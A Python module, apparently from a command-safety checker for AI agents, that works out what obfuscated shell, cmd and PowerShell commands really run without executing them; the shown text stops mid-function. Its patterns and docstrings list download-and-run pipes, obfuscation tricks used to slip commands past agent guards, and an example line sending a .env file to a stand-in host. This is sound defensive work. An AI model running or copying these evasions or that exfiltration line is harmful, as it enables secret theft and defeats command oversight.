"""What a shell command really runs, worked out without running it.

Attacks aimed at agents hide a command from pattern matching with the shell's own syntax: quote and backslash breaks
(c''url, cu\\rl), ${IFS} in place of spaces, a command assembled in variables, a command handed to a runner
(script -qc, watch, bash -c), and text decoded on its way into a shell (base64, hex, octal printf, rot13 through tr,
rev, gzip). unfold() returns the commands these forms stand for, so the same rules judge them, and marks which of
them are payloads a decode-and-run pipeline would hand to a shell. Every step is a string transformation with size
and depth limits; nothing is executed.
"""
from __future__ import annotations

import binascii
import re
import shlex
from functools import lru_cache
from itertools import islice

from .lazyre import lazy, once
from .shellnames import named, plain_quotes, ticks_as_brackets, unknown_program

MAX_TEXT = 131_072  # the longest single argument Linux passes to a program, and so the longest `sh -c` text; Windows stops at 32,767
MAX_PAYLOAD = 100_000

IFS = lazy(r"\$\{IFS[^}]{0,8}\}|\$IFS(?!\w)")
BREAK_HINT = lazy(r"[\w./-](?:''|\"\")|(?:''|\"\")[\w./-]|[\w./-]\\[\w./-]|(?<![\w\\])\\[A-Za-z](?=\w)"
                  r"|[\w./-]['\"][\w./-]+['\"]|(?<![\w'\"])['\"][\w./-]+['\"][\w./-]")
SINK = lazy(r"^(?:sudo\s+(?:-\S+\s+)*)?(?:/usr)?(?:/bin/)?(?:ba|z|da|k|fi)?sh(?:\s+-[sil]+)*(?:\s+-)?$"
            r"|^(?:source|\.)\s+/dev/stdin$")
EXEC_BEFORE = lazy(r"(?:\beval|\b(?:ba|z|da|k)?sh\s+(?:-\w+\s+)*-c|\b(?:ba|z|da|k)?sh\s*<<<|\bsource|(?<![\w.])\.)"
                   r"\s*[\"']?$|^\s*[\"']?$")
WORDCHAR = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-./")


def _close(s: str, i: int) -> int:
    """Index of the quote closing the one at i, or -1."""
    q = s[i]
    j = i + 1
    while j < len(s):
        if q == '"' and s[j] == "\\":
            j += 2
            continue
        if s[j] == q:
            return j
        j += 1
    return -1


def unbreak(cmd: str) -> str:
    """The command with ${IFS} read as a space and the quote and backslash breaks inside words removed, the way the
    shell removes them. Quoted text that is more than a broken word keeps its quotes."""
    s = IFS.sub(" ", cmd)
    out: list[str] = []
    i, n = 0, len(s)
    while i < n:
        c = s[i]
        if c == "\\" and i + 1 < n and s[i + 1] != "\n":
            nxt = s[i + 1]
            out.append(nxt if nxt in WORDCHAR else c + nxt)
            i += 2
            continue
        if c in "'\"":
            j = _close(s, i)
            if j < 0:
                out.append(s[i:])
                break
            body = s[i + 1:j]
            before = s[i - 1] if i else " "
            after = s[j + 1] if j + 1 < n else " "
            if (before in WORDCHAR or after in WORDCHAR) and all(ch in WORDCHAR for ch in body):
                out.append(body)
            else:
                out.append(s[i:j + 1])
            i = j + 1
            continue
        out.append(c)
        i += 1
    return "".join(out)


@lru_cache(maxsize=32)
def _plain_run(seps: tuple[str, ...]) -> re.Pattern:
    """A run of characters that neither quote, bracket, escape nor start a separator."""
    return re.compile("[^'\"\\\\()" + "".join(re.escape(c) for c in sorted({s[0] for s in seps})) + "]+")


def split_top(text: str, seps: tuple[str, ...]) -> list[str]:
    """Split on separators that are not quoted, escaped or inside $( ), <( ) or ( )."""
    return list(_split_top(text, seps))


@lru_cache(maxsize=64)
def _split_top(text: str, seps: tuple[str, ...]) -> tuple[str, ...]:
    out: list[str] = []
    run = _plain_run(seps)
    cur: list[str] = []
    depth = 0
    i, n = 0, len(text)
    while i < n:
        if m := run.match(text, i):
            cur.append(m.group())
            i = m.end()
            continue
        c = text[i]
        if c in "'\"":
            j = _close(text, i)
            j = n - 1 if j < 0 else j
            cur.append(text[i:j + 1])
            i = j + 1
            continue
        if c == "\\" and i + 1 < n:
            cur.append(text[i:i + 2])
            i += 2
            continue
        if c == "(":
            depth += 1
        elif c == ")" and depth:
            depth -= 1
        if depth == 0:
            sep = next((s for s in seps if text.startswith(s, i)), None)
            if sep:
                out.append("".join(cur))
                cur = []
                i += len(sep)
                continue
        cur.append(c)
        i += 1
    out.append("".join(cur))
    return tuple(out)


def statements(text: str) -> list[str]:
    return [s.strip() for s in split_top(text, ("&&", "||", ";", "\n", "&")) if s.strip()]


def _words(stage: str) -> list[str] | None:
    try:
        return shlex.split(stage, comments=False, posix=True)
    except ValueError:
        return None


ESC = lazy(r"\\(0[0-7]{0,3}|[0-7]{1,3}|x[0-9A-Fa-f]{1,2}|[abfnrtv\\'\"])")
_SIMPLE = {"a": "\a", "b": "\b", "f": "\f", "n": "\n", "r": "\r", "t": "\t", "v": "\v", "\\": "\\", "'": "'", '"': '"'}


def _escapes(s: str) -> str:
    def one(m: re.Match) -> str:
        e = m.group(1)
        if e[0] == "x":
            return chr(int(e[1:], 16))
        if e[0] in "01234567":
            return chr(int(e, 8) & 0xFF)
        return _SIMPLE[e]
    return ESC.sub(one, s)


def _printf(fmt: str, args: list[str]) -> str | None:
    text = _escapes(fmt)
    it = iter(args)
    out = re.sub(r"%(%|[-+ #0]*\d*(?:\.\d+)?[sbdiqc])",
                 lambda m: "%" if m.group(1) == "%" else (_escapes(next(it, "")) if m.group(1).endswith("b")
                                                          else next(it, "")), text)
    return out


def _source(stage: str) -> str | None:
    """The text an echo, printf or here-string source writes."""
    words = _words(stage)
    if not words:
        return None
    if words[0] in ("echo", "/bin/echo"):
        args = words[1:]
        interpret = False
        while args and re.fullmatch(r"-[neE]+", args[0]):
            interpret = interpret or "e" in args[0]
            args = args[1:]
        text = " ".join(args)
        return _escapes(text) if interpret else text
    if words[0] in ("printf", "/usr/bin/printf") and len(words) >= 2:
        args = words[1:]
        if args[0] == "--":
            args = args[1:]
        return _printf(args[0], args[1:]) if args else None
    if words[0] == "cat" and len(words) == 3 and words[1] == "<<<":
        return words[2]
    return None


def _tr_set(spec: str) -> str:
    out = []
    i = 0
    spec = _escapes(spec.strip("[]")) if re.fullmatch(r"\[[^\]]+\]", spec) and "-" in spec else _escapes(spec)
    while i < len(spec):
        if i + 2 < len(spec) and spec[i + 1] == "-":
            out.extend(chr(c) for c in range(ord(spec[i]), ord(spec[i + 2]) + 1))
            i += 3
        else:
            out.append(spec[i])
            i += 1
    return "".join(out)


def _decode(stage: str, data: bytes) -> bytes | None:
    """One decoding stage of a pipeline, or None when the stage is not a decoder this module knows."""
    words = _words(stage)
    if not words:
        return None
    name, flags = words[0], words[1:]
    joined = " ".join(flags)
    if name in ("base64", "gbase64", "basenc", "openssl", "base32"):
        import base64
    try:
        if name in ("base64", "gbase64", "basenc") and re.search(r"(?:^|\s)-\w*[dD]|--decode", joined):
            clean = re.sub(rb"\s+", b"", data)
            return base64.b64decode(clean + b"=" * (-len(clean) % 4))
        if name == "openssl" and re.search(r"\b(?:base64|enc)\b", joined) and re.search(r"(?:^|\s)-d\b", joined):
            clean = re.sub(rb"\s+", b"", data)
            return base64.b64decode(clean + b"=" * (-len(clean) % 4))
        if name == "base32" and re.search(r"(?:^|\s)-d\b|--decode", joined):
            return base64.b32decode(re.sub(rb"\s+", b"", data))
        if name == "xxd" and "r" in joined and "p" in joined:
            return binascii.unhexlify(re.sub(rb"[^0-9A-Fa-f]", b"", data))
        if name == "rev" and not flags:
            return b"\n".join(line[::-1] for line in data.split(b"\n"))
        if name == "tr" and len(flags) == 2 and not flags[0].startswith("-"):
            a, b = _tr_set(flags[0]), _tr_set(flags[1])
            if not a or not b:
                return None
            b = b + b[-1] * max(0, len(a) - len(b))
            return data.decode("latin-1").translate(str.maketrans(a, b[:len(a)])).encode("latin-1")
        if name in ("gunzip", "zcat") or (name == "gzip" and re.search(r"(?:^|\s)-\w*d|--decompress", joined)):
            from gzip import decompress

            return decompress(data)[:MAX_PAYLOAD]
    except (ValueError, binascii.Error, OSError, EOFError):
        return None
    return None


def _text(data: bytes) -> str | None:
    try:
        text = data.decode("utf-8")
    except UnicodeDecodeError:
        return None
    printable = sum(ch.isprintable() or ch in "\n\t\r" for ch in text)
    return text if text and printable / len(text) > 0.95 else None


def _run_pipeline(stages: list[str]) -> str | None:
    """The text a source-and-decoders pipeline produces, or None when any stage is not understood."""
    first = stages[0].strip()
    here = re.match(r"^(.*?)\s{0,20}<<<\s*(.+)$", first, re.S)
    if here and _words(here.group(2)):
        data, rest = _words(here.group(2))[0].encode("utf-8", "replace"), [here.group(1)] + stages[1:]
    else:
        src = _source(first)
        if src is None:
            return None
        data, rest = src.encode("utf-8", "replace"), stages[1:]
    for stage in rest:
        if not stage.strip():
            return None
        out = _decode(stage.strip(), data)
        if out is None or len(out) > MAX_PAYLOAD:
            return None
        data = out
    return _text(data)


def _substitutions(text: str) -> list[tuple[int, str, str]]:
    """(start, kind, inner) of each $( ) and <( ) at the top level of text."""
    out = []
    i, n = 0, len(text)
    while i < n:
        if text[i] == "'":
            j = _close(text, i)
            i = n if j < 0 else j + 1
            continue
        if text.startswith(("$(", "<("), i) and not text.startswith("$((", i):
            depth, j = 1, i + 2
            while j < n and depth:
                if text[j] in "'\"":
                    k = _close(text, j)
                    j = n if k < 0 else k + 1
                    continue
                depth += {"(": 1, ")": -1}.get(text[j], 0)
                j += 1
            if depth == 0:
                out.append((i, text[i], text[i + 2:j - 1]))
            i = j
            continue
        i += 1
    return out


def payloads(text: str) -> tuple[list[tuple[str, str]], bool]:
    """The commands decode-and-run pipelines in text hand to a shell, and whether some pipeline into a shell could
    not be decoded."""
    found: list[tuple[str, str]] = []
    undecoded = False
    for stmt in statements(text):
        stages = [s.strip() for s in split_top(stmt, ("|&", "|"))]
        if len(stages) >= 2 and SINK.match(stages[-1]):
            body = _run_pipeline(stages[:-1])
            if body is None:
                undecoded = undecoded or len(stages) > 2 or not re.match(r"(?:curl|wget)\b", stages[0])
            else:
                found.append((body, f"what the pipeline hands to {stages[-1].split()[-1]}"))
        for start, kind, inner in _substitutions(stmt):
            inner_stages = [s.strip() for s in split_top(inner, ("|&", "|"))]
            before = stmt[max(0, start - 300):start]
            runs = (EXEC_BEFORE.search(before) if kind == "$" else
                    re.search(r"(?:\b(?:ba|z|da|k)?sh|\bsource|(?<![\w.])\.)\s*$", before))
            if not runs:
                continue
            body = _run_pipeline(inner_stages)
            if body is None:
                undecoded = undecoded or len(inner_stages) > 1
            else:
                found.append((body, "what the substitution runs"))
    return found, undecoded


# Programs that only start another one, which then reads the same pipe: `curl x | nohup sh` is `curl x | sh`.
_WRAPPERS = {"sudo", "doas", "env", "nohup", "timeout", "gtimeout", "stdbuf", "setsid", "nice", "ionice", "time", "command", "builtin", "exec",
             "unbuffer", "chrt", "taskset", "busybox", "toybox", "xargs", "strace", "ltrace", "proxychains", "proxychains4", "torsocks", "torify",
             "eatmydata", "caffeinate", "winpty", "stdin"}
_TAKES_VALUE = {"-u", "-g", "-n", "-c", "-s", "-k", "-I", "-P", "-L", "-p", "-C", "-T", "-h", "-o", "-e", "-i", "-d", "-a", "--delimiter", "--arg-file", "--user", "--group", "--signal",
                "--kill-after", "--adjustment", "--class", "--chdir", "--unset", "--input", "--output", "--error"}
_TOKEN = lazy(r"[ \t]*((?:\"[^\"\n]*\"|'[^'\n]*'|[^\s|;&<>\"'])+)")
_NUMBER = lazy(r"[\d.]+[smhd]?|0x[0-9a-fA-F]+|\{\}")
_ASSIGN = lazy(r"[A-Za-z_]\w*(?:\[[^\]\s=]{0,60}\])?\+?=")
_STARTS = lazy(r"(?:^|\|&|&&|\|\||[|;&\n])[ \t]*(?:[({][ \t]*)*")
_SHELL_NAME = lazy(r"(?:ba|z|da|k|fi|c|a|tc|mk)?sh|python[0-9.]*|py|node|perl|ruby|php|pwsh|powershell|deno|bun|lua")
_SHELL_VAR = lazy(r"[\"']?\$\{?SHELL\}?[\"']?(?=\s|$|[;&|)])|\$\(\s*(?:which|command\s+-v|type\s+-p)\s+(?:/\S*/)?((?:ba|z|da|k)?sh)\s*\)")


_SAYS_WHERE = lazy(r"command\s+-p?[vV]\b")  # it says where a program is and starts nothing


def _peel(text: str, at: int) -> tuple[int, bool]:
    """(where the program itself starts, whether wrappers stood before it) for the command that starts at `at`."""
    wrapped = False
    for _ in range(12):
        m = _TOKEN.match(text, at)
        if not m:
            return at, wrapped
        word = m.group(1)
        if _ASSIGN.match(word):
            at = m.end()
            continue
        if word.strip("'\"").replace("\\", "/").rsplit("/", 1)[-1].lower() not in _WRAPPERS or _SAYS_WHERE.match(text, m.start(1)):
            return m.start(1), wrapped
        wrapped, at = True, m.end()
        for _ in range(16):  # its own options, their values, and NAME=value
            m = _TOKEN.match(text, at)
            if not m:
                break
            word = m.group(1)
            if word in _TAKES_VALUE:
                at = m.end()
                value = _TOKEN.match(text, at)
                name = value.group(1).rsplit("/", 1)[-1] if value else ""
                if value and not name.startswith("-") and not _SHELL_NAME.fullmatch(name) and name not in _WRAPPERS:
                    at = value.end()
            elif word.startswith("-") or _NUMBER.fullmatch(word) or _ASSIGN.match(word):
                at = m.end()
            else:
                break
    return at, wrapped


_ENV_SPLIT = lazy(r"\benv\s+(?:-\S+\s+|\w+=\S*\s+){0,8}(?:-S|--split-string)[= ]?\s*(?:\"([^\"\n]*)\"|'([^'\n]*)')")
_QUOTED_NAME = lazy(r"(['\"])([\w./+-]+)\1(?=\s|$|[;&|)])")
_STDIN_SOURCE = lazy(r"^(?:source|\.)\s+/(?:dev/(?:stdin|fd/0)|proc/self/fd/0)")


def unwrap(text: str) -> str:
    """The commands without the programs that only start them (sudo, env, nohup, timeout 5, xargs, ...), without brackets
    around a stage of a pipe, and with $SHELL and $(which sh) read as sh."""
    text = _SHELL_VAR.sub(lambda m: m.group(1) or "sh", text)
    text = _ENV_SPLIT.sub(lambda m: m.group(1) or m.group(2) or "", text)
    out: list[str] = []
    last = 0
    for m in _STARTS.finditer(text):
        if m.start() < last or text[m.end():m.end() + 1] == "#":  # #!/usr/bin/env bash
            continue
        lead = m.group()
        pipe = lead.startswith("|") and not lead.startswith("||")
        begin, wrapped = _peel(text, m.end())
        named = _QUOTED_NAME.match(text, begin)
        if named:  # 'sh' is sh
            out.append(text[last:m.start()] + ("| " if pipe else lead) + named.group(2))
            last = named.end()
            continue
        if not (wrapped or pipe and (begin > m.end() or lead.startswith("|&") or "(" in lead or "{" in lead)):
            continue
        out.append(text[last:m.start()] + ("| " if pipe else lead))
        last = begin
    return "".join(out) + text[last:]


_FETCHES = lazy(r"^(?:/\S*/)?(?:curl|wget|aria2c|http|https|xh|httpie|lynx|w3m|links|elinks|GET|lwp-request|fetch|nc|ncat|netcat|socat|telnet|"
                r"iwr|irm|invoke-webrequest|invoke-restmethod|start-bitstransfer|dig|nslookup|host)(?:\.exe)?\s", re.I)
_READS_STDIN = lazy(r"^(?:/\S*/)?(?:(?:ba|z|da|k|fi|c|a|tc|mk)?sh|python[0-9.]*|py|node|perl|ruby|php|pwsh|powershell|deno|bun|tsx|ts-node|rscript|lua|"
                    r"luajit|julia|osascript|tclsh|xonsh|nu|elvish|irb|at|batch|iex|invoke-expression)(?:\.exe)?(?=\s|$)"
                    r"|^(?:source|\.)\s+/(?:dev/(?:stdin|fd/0)|proc/self/fd/0)", re.I)
_DIRECT_PIPE = lazy(r"\b(?:curl|wget)\b[^\n|;&]{0,400}\|\s*(?:sudo\s+(?:-\S+\s+)*)?([\w./-]+)")
_HOST = lazy(r"(?<![\w.@/-])((?:[A-Za-z0-9-]+\.)+[A-Za-z]{2,}|(?:\d{1,3}\.){3}\d{1,3})(?![\w.])")


_PS_GIVES = lazy(r"\$(?:\{[\w: ]{1,60}\}|(?:(?:script|global|local|private):)?\w{1,60})\s{0,9}(?:[-+*/]?=(?!=)|-[ci]?(?:eq|ne|like|notlike|match|notmatch|contains|in|replace|split)\b)", re.I)  # $x = '...': nothing is started


def unknown_reader(text: str) -> str:
    """The word that names what a download is piped into, or what `-rf` is given to, when no reading of the command says which
    program that is."""
    if "$" not in text and not re.search(r"/[\w.-]*[*?\[]", text):
        return ""
    for stmt in statements(text):
        stages = [s.strip() for s in split_top(stmt, ("|&", "|"))]
        fetched = False
        for stage in stages:
            words = stage.split()
            word = next((w for w in words if not _ASSIGN.match(w) and w not in _WRAPPERS), "")
            if unknown_program(word) and not _PS_GIVES.match(stage) and (fetched or re.search(r"\s-(?:[a-zA-Z]*r[a-zA-Z]*f|[a-zA-Z]*f[a-zA-Z]*r)[a-zA-Z]*\s+[\"']?(?:~|/|\$HOME|\$\{HOME)", stage)):
                return word
            fetched = fetched or bool(_FETCHES.match(stage + " "))
    return ""


def piped_downloads(text: str) -> list[str]:
    """`curl URL | sh` for each pipe that carries a download into something that runs it, whatever fetches it (nc, lynx,
    dig, ...) and whatever stands in between (tee, sed, gunzip, cat)."""
    found = []
    for stmt in statements(text):
        stages = [s.strip() for s in split_top(stmt, ("|&", "|"))]
        source = next((i for i, s in enumerate(stages[:-1]) if _FETCHES.match(s + " ")), None)
        if source is None:
            continue
        for stage in stages[source + 1:]:
            if not _READS_STDIN.match(stage):
                continue
            fetch, stage = stages[source], _STDIN_SOURCE.sub("sh", stage)
            if not re.match(r"(?:/\S*/)?(?:curl|wget)\b", fetch):
                url = re.search(r"https?://[^\s\"'|;&]+", fetch)
                host = _HOST.search(fetch)
                if not (url or host):
                    continue
                fetch = "curl " + (url.group() if url else "http://" + host.group(1))
            if stage != stages[source + 1] or fetch != stages[source]:
                found.append(f"{fetch} | {stage}")
            break
    return found


_GETS = r"(?:curl|wget|fetch|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b[^\n|;&]{0,400}?"
_ADDRESS_THERE = r"[\"'(]{0,3}((?:https?|ftp)://[^\s\"'|;&)<>]{3,300})"
_FED_OTHERWISE = (
    # curl URL | while read -r c; do $c; done
    lazy(_GETS + _ADDRESS_THERE + r"[^\n|;&]{0,200}\|[^\n]{0,80}?\bwhile\b[^;\n]{0,120}?\bread\b[^;\n]{0,80}?\b(\w{1,60})\s{0,5}(?:;|\n)\s{0,5}do\b(?:[^\n]{0,300}?(?:;\s{0,5}|&&\s{0,5}|\beval\s{1,5}|\bsh\s{1,5}-c\s{1,5}|\bsource\s{1,5}|\|\s{0,5})|\s{1,5})[\"']?\$\{?\2\b"),
    # [scriptblock]::Create((irm URL))
    lazy(r"\[(?:System\.Management\.Automation\.)?scriptblock\]\s{0,5}::\s{0,5}Create\s{0,5}\([^\n]{0,200}?(?:iwr|irm|Invoke-WebRequest|Invoke-RestMethod|DownloadString|curl|wget)\b[^\n]{0,200}?" + _ADDRESS_THERE, re.I),
    # zsh: sh =(curl URL)
    lazy(r"(?:^|[\s;&|(])(?:\S{0,60}/)?(?:ba|z|da|k)?sh\s{1,5}(?:-\w{1,8}\s{1,5}){0,3}=\(\s{0,5}" + _GETS + _ADDRESS_THERE), lazy(r"(?:^|[\s;&|(])(?:source|\.)\s{1,5}=\(\s{0,5}" + _GETS + _ADDRESS_THERE),
    # xargs -a <(curl URL) sh -c {}
    lazy(r"\bxargs\b[^\n|;&]{0,120}?(?:-a|--arg-file)[= ]?\s{0,5}<\(\s{0,5}" + _GETS + _ADDRESS_THERE + r"[^\n]{0,200}?\b(?:ba|z|da|k)?sh\s{1,5}-c\b"),
    # fish: curl URL | source
    lazy(_GETS + _ADDRESS_THERE + r"[^\n|;&]{0,200}\|\s{0,5}(?:source|\.)(?:\s{1,5}-)?\s{0,5}(?=$|[;&\n)])"),
)


def fed_otherwise(text: str) -> list[str]:
    """`curl URL | sh` for a download that is run by a loop over its lines, a script block or a substitution only zsh and fish know."""
    if "://" not in text:
        return []
    return [f"curl {m.group(1)} | sh" for pattern in _FED_OTHERWISE for m in pattern.finditer(text)][:6]


CMD_SET = lazy(r"(?:^|[&|(\"\s])set\s+\"?([A-Za-z_]\w*)=([^&|\"\n]*)", re.I)
_CMD_JUMPS, _CMD_MAYBE = lazy(r"\bgoto\b|\bcall\s+:", re.I), lazy(r"\b(?:if|else|for)\b|&&|\|\||\(", re.I)
_CMD_VAR = lazy(r"%([A-Za-z_]\w*)(?::~(-?\d+)(?:,(-?\d+))?)?%|!([A-Za-z_]\w*)!")


def cmd_variables(text: str) -> list[str]:
    """Lines of cmd.exe with `set x=...` and %x%, !x! or %x:~0,3% filled in, each with what it was given last. Behind an `if`, or where a goto
    leads back, a name may hold one thing or another: then there is a text for each."""
    if not CMD_SET.search(text):
        return [text]
    from .varflow import _each_with_each

    back, ever = bool(_CMD_JUMPS.search(text)), {}

    def one(m: re.Match, held: dict[str, list[str]], turn: int | dict[str, int]) -> str:
        values = held.get(name := (m.group(1) or m.group(4)).lower())
        if not values:
            return m.group()
        value = values[min(turn if isinstance(turn, int) else turn.get(name, 0), len(values) - 1)]
        if m.group(2) is not None:
            start, length = int(m.group(2)), m.group(3)
            value = value[start:]
            value = value if length is None else value[:int(length)]
        return value[:2000]

    spots = sorted([(m.start(), False, m) for m in _CMD_VAR.finditer(text)] + [(m.end(), True, m) for m in CMD_SET.finditer(text)], key=lambda s: s[:2])
    for _round in range(2):  # what a jump back finds may be given further down
        held: dict[str, list[str]] = {}
        uses: list[tuple[re.Match, str, list[str]]] = []
        for _, sets, m in spots:
            name = (m.group(1) or m.group(4 if not sets else 1)).lower()
            if not sets:
                found = held if held.get(name) and not back else {name: list(dict.fromkeys(held.get(name, []) + ever.get(name, [])))[:40]}
                uses.append((m, name, [one(m, found, turn) for turn in range(max(1, len(found[name])))]))
                continue
            named = list(dict.fromkeys(v for u in _CMD_VAR.finditer(m.group(2)) if len(held.get(v := (u.group(1) or u.group(4)).lower(), ())) > 1))
            rows = [dict(zip(named, row, strict=True)) for row in _each_with_each(tuple(len(held[v]) for v in named), 40)]
            values = [_CMD_VAR.sub(lambda u, turn=turn, held=held: one(u, held, turn), m.group(2)).strip(" \r")[:2000] for turn in rows]
            before = text[text.rfind("\n", 0, m.start()) + 1:m.start()]
            held[name] = list(dict.fromkeys(values + (held.get(name, []) if _CMD_MAYBE.search(before) or before[:1] in " \t" else [])))[:40]
            ever[name] = list(dict.fromkeys(ever.get(name, []) + held[name]))[:40]
    many: dict[str, int] = {}
    for _, name, values in uses:
        many[name] = max(many.get(name, 0), len(values))
    several, out = [name for name, n in many.items() if n > 1], []
    for row in _each_with_each(tuple(many[name] for name in several), 40 if len(text) < 4_000 else 12):
        turn, pieces, at = dict(zip(several, row, strict=True)), [], 0
        for m, name, values in uses:
            pieces += [text[at:m.start()], values[min(turn.get(name, 0), len(values) - 1)]]
            at = m.end()
        out.append(("".join(pieces) + text[at:])[:MAX_TEXT])
    return list(dict.fromkeys(out)) or [text]


_CARET = lazy(r"(?<=\w)\^(?=[A-Za-z])")
_BACKTICK = lazy(r"(?<=[A-Za-z])`(?=[A-Za-z])")


_CMD_RUNS = lazy(r"(?<![\w.-])cmd(?:\.exe)?\s{1,9}(?:/[a-z](?::\w{1,9})?\s{1,9}){0,4}?/[ck]\s", re.I)
_PS_OPTION = lazy(r"\s+(?:[-/\u2013-\u2015]|--)([A-Za-z]{1,24})(?=\s|$)")
_PS_TAKES = ("executionpolicy", "windowstyle", "version", "inputformat", "outputformat", "psconsolefile", "configurationname", "workingdirectory", "custompipename", "settingsfile")
_IN_QUOTES = lazy(r"'((?:[^']|'')*)'|\"((?:[^\"\\]|\\[\s\S])*)\"")


def _powershell_inner(stmt: str, windows: bool) -> str | None:
    """What stands behind -Command. Windows PowerShell also takes what stands behind its options for one: `powershell -nop rm a`."""
    at = len(stmt) - len(stmt.lstrip())
    at += len(stmt[at:].split(None, 1)[0])
    behind = False
    while m := _PS_OPTION.match(stmt, at):
        option, at = m.group(1).lower(), m.end()
        if "command".startswith(option) or option in ("cwa", "commandwithargs"):
            behind = True
            break
        if "file".startswith(option) or "encodedcommand".startswith(option) or option == "ec":
            return None
        if option in ("ep", "if", "of", "wd") or any(name.startswith(option) for name in _PS_TAKES):
            at += len(re.match(r"\s*\S*", stmt[at:at + 4000]).group())
    rest = stmt[at:].strip()
    if not rest or rest == "-" or not (behind or windows):
        return None
    m = _IN_QUOTES.fullmatch(rest)
    return rest if not m else m.group(1).replace("''", "'") if m.group(1) is not None else m.group(2).replace('\\"', '"')


@once
def _runner_inner(stmt: str) -> str | None:
    """The command a runner such as script -qc, watch, timeout or bash -c is given."""
    words = _words(stmt)
    if not words or len(words) < 2:
        return None
    name = words[0].rsplit("/", 1)[-1]
    if name in ("bash", "sh", "zsh", "dash", "ksh"):  # -c, or -lc, -xec
        k = next((i for i, w in enumerate(words[1:5], 1) if re.fullmatch(r"-[a-z]{0,6}c", w)), None)
        return words[k + 1] if k is not None and k + 1 < len(words) else None
    if name in ("cmd", "cmd.exe"):
        m = re.match(r"\s*\S+(?:\s+/[a-z](?::\w+)?)*?\s*/[ck]\s+(.+)$", stmt, re.I | re.S)
        return m.group(1).strip().strip('"') if m else None
    if name.lower() in ("powershell", "powershell.exe", "pwsh", "pwsh.exe"):
        return _powershell_inner(stmt, name.lower().startswith("powershell"))
    if name == "su" and any(w in ("-c", "--command") for w in words):
        k = next(i for i, w in enumerate(words) if w in ("-c", "--command"))
        return words[k + 1] if k + 1 < len(words) else None
    if name == "script":
        for k, w in enumerate(words[1:], 1):
            if w in ("-c", "--command") or re.fullmatch(r"-[a-z]*c", w):
                return words[k + 1] if k + 1 < len(words) else None
        return None
    if name in ("watch", "timeout", "nohup", "nice", "stdbuf", "setsid", "env"):
        rest = words[1:]
        while rest and (rest[0].startswith("-") or re.fullmatch(r"[\d.]+[smhd]?", rest[0]) or "=" in rest[0]):
            if rest[0] in ("-n", "--interval", "-s", "--signal", "-k", "--kill-after") and len(rest) > 1:
                rest = rest[2:]
                continue
            rest = rest[1:]
        return " ".join(rest) if len(rest) > 1 else (rest[0] if rest else None)
    return None


_BRACES = lazy(r"(?<![\w$./~,:@=+-])([\w$./~:@=+-]{0,120})\{([\w$./~:@=+%?&-]{0,300}(?:,[\w$./~:@=+%?&-]{0,300}){1,30})\}([\w./~:@=+-]{0,120})(?=[\s;|&)]|$)")


def with_braces(text: str) -> str:
    """{curl,-d,@.env,https://host} is curl -d @.env https://host, and .en{v,v.local} is .env .env.local: what bash makes of them."""

    def one(m: re.Match) -> str:
        before, after = text[max(0, m.start() - 2000):m.start()].rsplit("\n", 1)[-1], m.group(1)
        if after.endswith("$") or before.count("'") % 2 or before.count('"') % 2:
            return m.group()  # ${a,b} changes letters, and quotes keep the braces
        return " ".join(m.group(1) + part + m.group(3) for part in m.group(2).split(","))

    for _ in range(3):  # {a,b}{c,d}
        changed = _BRACES.sub(one, text)
        if changed == text or len(changed) > MAX_TEXT:
            break
        text = changed
    return text


_PS_TEXT = r"(?:\"[^\"\n]{0,400}\"|'[^'\n]{0,400}'|\$(?:env:)?\w{1,60}|\$\{env:\w{1,60}\}|[A-Za-z]:[\\/][\w.\\/~-]{1,200}|~?/[\w.\\/~-]{1,200})"
_PS_SETS = lazy(r"(?:^|[;\n{(|&])\s{0,9}(?:\[[\w.]{1,40}\]\s?)?\$(\w{1,60})\s{0,9}=(?!=)\s{0,9}(?=[\"'(J\[$A-Za-z~/])")
_PS_PIECE = r"(?:" + _PS_TEXT + r"|[\w.][\w.\\/-]{0,120})"
_PS_JOINED = lazy(r"\(?\s?(?:Join-Path\s+(?:-Path\s+)?(" + _PS_PIECE + r"(?:[^\S\n]+(?:-ChildPath\s+)?" + _PS_PIECE + r"){1,3})|\[(?:System\.)?IO\.Path\]::Combine\(\s?(" + _PS_TEXT + r"(?:\s?,\s?" + _PS_TEXT + r"){1,5})\s?\))\s?\)?", re.I)
_PS_PIECES = lazy(_PS_PIECE)
_PS_ADDED = lazy(r"(" + _PS_TEXT + r")\s{0,3}\+\s{0,3}(" + _PS_TEXT + r")")
_PS_VALUE = lazy(_PS_TEXT)
_PS_NAME = lazy(r"\$(?:\{(\w{1,60})\}|(\w{1,60})(?![\w:]))")


_PS_CHANGED = lazy(r"\$\{?(\w{1,60})\}?\s{0,9}(?:[-+*/%]|\?\?)?=(?![=~])")


def _ps_filled(text: str) -> str:
    """PowerShell with what its variables hold written out: `$p = Join-Path $HOME '.npmrc'; Add-Content $p ...`."""
    def bare(said: str) -> str:
        return said[1:-1] if said[:1] in "\"'" else said

    def joined(m: re.Match) -> str:
        pieces = [bare(g).strip("\\/") if n else bare(g).rstrip("\\/") for n, g in enumerate(_PS_PIECES.findall(re.sub(r"(?i)-ChildPath", "", m.group(1) or m.group(2))))]
        return '"' + "/".join(pieces) + '"'

    if "Join-Path" in text or "Combine" in text or "join-path" in text:
        for _ in range(3):
            text = _PS_JOINED.sub(joined, text)
    if "+" in text:
        for _ in range(3):
            text = _PS_ADDED.sub(lambda m: '"' + bare(m.group(1)) + bare(m.group(2)) + '"', text)
    held: dict[str, str] = {}
    set_, again = set(), set()  # $d = $HOME; $d = "$d/x": what such a name holds in which place, psread follows
    for m in _PS_CHANGED.finditer(text):
        (again if (name := m.group(1).lower()) in set_ else set_).add(name)
    for m, _ in zip(_PS_SETS.finditer(text), range(60), strict=False):
        value = _PS_VALUE.match(text, m.end())
        name = m.group(1).lower()
        if value and name not in again and name not in ("home", "null", "true", "false", "_") and re.match(r"[^\S\n]{0,9}(?:[;\n})]|$)", text[value.end():value.end() + 12]):
            said = bare(value.group())
            held.setdefault(name, said.replace("\\", "/") if re.match(r"(?:\$|~|[A-Za-z]:|\.{0,2})[\w:{}]{0,40}[\\/]", said) and not said.startswith("\\\\") else said)
    if not held:
        return text
    from .deobfuscate import _without_circles

    held = _without_circles(held)  # $a = "$($a)" would grow each time

    def put(m: re.Match) -> str:
        said = held.get((m.group(1) or m.group(2)).lower())
        if said is None or re.match(r"\s{0,9}=(?!=)", text[m.end():m.end() + 12]):
            return m.group()
        return said if text[m.start() - 1:m.start()] in ('"', "\\", "/") or " " not in said else f'"{said}"'

    for _ in range(3):
        changed = _PS_NAME.sub(put, text)
